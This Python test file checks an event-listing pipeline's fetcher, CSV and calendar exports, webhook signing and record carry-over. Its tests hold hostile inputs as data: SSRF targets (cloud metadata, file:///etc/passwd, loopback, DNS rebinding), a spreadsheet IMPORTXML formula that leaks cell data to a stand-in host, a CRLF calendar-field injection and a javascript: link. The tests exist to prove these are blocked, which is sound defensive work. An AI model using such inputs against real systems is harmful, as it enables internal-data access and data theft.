"""The daily run around the rules: safe fetching, published formats, the change feed and carried records."""

import contextlib
import io
import os
import time
import unittest
from unittest import mock

from helpers import D, ev
from radar import __main__ as pipeline, export, fetch, model


class FetchSafety(unittest.TestCase):
    """Only public http(s) hosts, and a polite but bounded crawl delay."""

    def test_ssrf_guard(self):
        for bad in ("http://127.0.0.1/", "http://localhost/", "http://169.254.169.254/latest/meta-data",
                    "http://10.0.0.5/", "file:///etc/passwd", "ftp://example.com/", "http://user:pw@example.com/",
                    "http://[::1]/"):
            with self.assertRaises(fetch.UnsafeURL, msg=bad):
                fetch.check_public(bad)

    def test_dns_rebinding_cannot_reach_an_internal_address(self):
        # The host looks public when first checked, then answers 127.0.0.1 when the connection is made
        import socket
        answers = iter([[(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 80))],
                        [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("127.0.0.1", 80))]])
        connected = []
        with mock.patch.object(fetch.socket, "getaddrinfo", lambda *a, **k: next(answers)), \
                mock.patch.object(fetch.socket.socket, "connect", lambda self, addr: connected.append(addr)):
            fetch.check_public("http://rebind.example/")
            with self.assertRaises(fetch.UnsafeURL):
                fetch._connect_public(("rebind.example", 80), 5)
        self.assertEqual(connected, [])

    def test_connection_uses_the_checked_address(self):
        import socket
        public = [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("93.184.216.34", 443))]
        connected = []
        with mock.patch.object(fetch.socket, "getaddrinfo", lambda *a, **k: public), \
                mock.patch.object(fetch.socket.socket, "connect", lambda self, addr: connected.append(addr)):
            fetch._connect_public(("site.example", 443), 5).close()
        self.assertEqual(connected, [("93.184.216.34", 443)])

    def test_huge_crawl_delay_is_capped(self):
        class Robots:          # a robots.txt asking for an hour between requests
            def can_fetch(self, agent, url):
                return True

            def crawl_delay(self, agent):
                return 3600
        f = fetch.Fetcher(min_delay=0)
        f._robots_for = lambda url: ("https://x.example", Robots())
        f._raw_get = lambda url: "ok"
        f._last_hit["https://x.example"] = time.monotonic()
        waits = []
        with mock.patch.object(fetch.time, "sleep", waits.append):
            self.assertEqual(f.get("https://x.example/a"), "ok")
        self.assertTrue(waits)
        self.assertLessEqual(max(waits), fetch.MAX_CRAWL_DELAY)


class PublishedFormats(unittest.TestCase):
    """Spreadsheet, calendar and record safety."""

    def test_ics_folds_utf8_safely(self):
        out = export._ics("t", [("1", D(2026, 1, 1), D(2026, 1, 1), "معرض " * 40, "", "", "", False)],
                          "20260101T000000Z")
        for line in out.split("\r\n"):
            self.assertLessEqual(len(line.encode()), 75)

    def test_csv_cells_cannot_become_formulas(self):
        self.assertEqual(export._cell('=IMPORTXML("https://x/?"&A1,"//a")'), '\'=IMPORTXML("https://x/?"&A1,"//a")')
        self.assertEqual(export._cell("@SUM(A1)"), "'@SUM(A1)")
        self.assertEqual(export._cell("Oman Fintech Summit"), "Oman Fintech Summit")

    def test_ics_timed_event_and_safe_url(self):
        out = export._ics("t", [("1", D(2026, 11, 2), D(2026, 11, 2), "Forum", "", "https://x.om/a\r\nBEGIN:VEVENT", "",
                                 False, "11:00", "13:30")], "20260101T000000Z")
        self.assertIn("DTSTART;TZID=Asia/Muscat:20261102T110000", out)
        self.assertIn("DTEND;TZID=Asia/Muscat:20261102T133000", out)
        self.assertIn("TZID:Asia/Muscat", out)
        self.assertEqual(out.count("\r\nBEGIN:VEVENT"), 1)                             # no injected event line
        self.assertIn("URL:https://x.om/aBEGIN:VEVENT", out)

    def test_record_keeps_only_web_links(self):
        e = ev("Pitch Night", D(2026, 12, 1), url="javascript:alert(1)", organizer_url="https://org.example")
        rec = export.record(e, {}, [], model.UPCOMING, 0)
        self.assertEqual((rec["url"], rec["organizer_url"]), ("", "https://org.example"))


class ChangeFeed(unittest.TestCase):
    """The ERP contract: change entries and the signed webhook."""

    def test_change_entry_contract(self):
        rec = {"id": "abc", "version": 3}
        c = export.change(7, "event.updated", rec, "2026-10-25T03:00:00+00:00")
        self.assertEqual((c["sequence"], c["idempotency_key"], c["schema_version"]),
                         (7, "abc:3:event.updated", export.SCHEMA_VERSION))

    def test_unsigned_webhook_is_not_sent(self):
        with mock.patch.dict(os.environ, {"RADAR_WEBHOOK_URL": "https://erp.example/hook"}):
            os.environ.pop("RADAR_WEBHOOK_SECRET", None)
            with mock.patch.object(export.urllib.request, "build_opener") as opener, \
                    contextlib.redirect_stdout(io.StringIO()) as out:
                self.assertIsNone(export.send_webhook([{"sequence": 1}]))
        opener.assert_not_called()
        self.assertIn("RADAR_WEBHOOK_SECRET", out.getvalue())


class CarryAndTombstone(unittest.TestCase):
    """Known records missing from today's run: kept, restored, kept as Removed, or tombstoned."""

    TODAY = D(2026, 12, 1)

    @staticmethod
    def known(start, end, sources, status=model.UPCOMING, **extra):
        return {"a": {"id": "a", "kind": "event", "title": "Oman Agrofood", "start": start, "end": end, "sources": sources,
                      "status": status, "version": 1, "fingerprint": "fp", "series": "agrofood", **extra}}

    def carry(self, known):
        records = []
        changes, vanished, seq = pipeline.carry_and_tombstone(known, records, set(), self.TODAY, 7, "2026-12-01T03:00:00+00:00")
        return records, changes, vanished, seq

    def test_started_event_missing_today_is_kept_as_ongoing(self):
        # listings drop an event once it has begun (OCEC's calendar lists from today): not a removal
        records, changes, vanished, seq = self.carry(self.known("2026-11-28", "2026-12-05", ["venue:OCEC"]))
        [r] = records
        self.assertEqual((r["status"], r["version"], r["_fp"]), (model.ONGOING, 1, "fp"))
        self.assertNotIn("series", r)
        self.assertEqual((changes, vanished, seq), ([], [], 7))

    def test_record_removed_after_its_start_is_restored(self):
        records, changes, vanished, seq = self.carry(self.known("2026-11-28", "2026-12-05", ["venue:OCEC"],
                                                                status=model.REMOVED, removed_on="2026-11-30"))
        [r] = records
        self.assertEqual((r["status"], r["version"], r["_fp"]), (model.ONGOING, 2, None))
        self.assertNotIn("removed_on", r)
        self.assertEqual((changes, seq), ([], 7))

    def test_upcoming_event_gone_from_a_healthy_source_is_tombstoned(self):
        # (a failing source's events never reach this step missing: fetch_sources carries them over)
        records, changes, vanished, seq = self.carry(self.known("2026-12-10", "2026-12-12", ["venue:OCEC"]))
        [r] = records
        self.assertEqual((r["status"], r["removed_on"], r["version"], r["workflow"]), (model.REMOVED, "2026-12-01", 2, {}))
        self.assertNotIn("fingerprint", r)
        self.assertEqual(([c["type"] for c in changes], [c["sequence"] for c in changes], seq, vanished),
                         (["event.removed"], [8], 8, []))

    def test_vanished_news_lead_is_an_alert_not_a_removal(self):
        # papers rotate stories out of their feeds: that is not a removal, but worth a look
        records, changes, vanished, seq = self.carry(self.known("2026-12-10", "2026-12-10", ["news:alroya"],
                                                                status=model.LEAD))
        self.assertEqual((records, changes, seq), ([], [], 7))
        self.assertEqual([(v["type"], v["alert"], v["entity"]) for v in vanished],
                         [("vanished lead", True, "Oman Agrofood")])


if __name__ == "__main__":
    unittest.main()
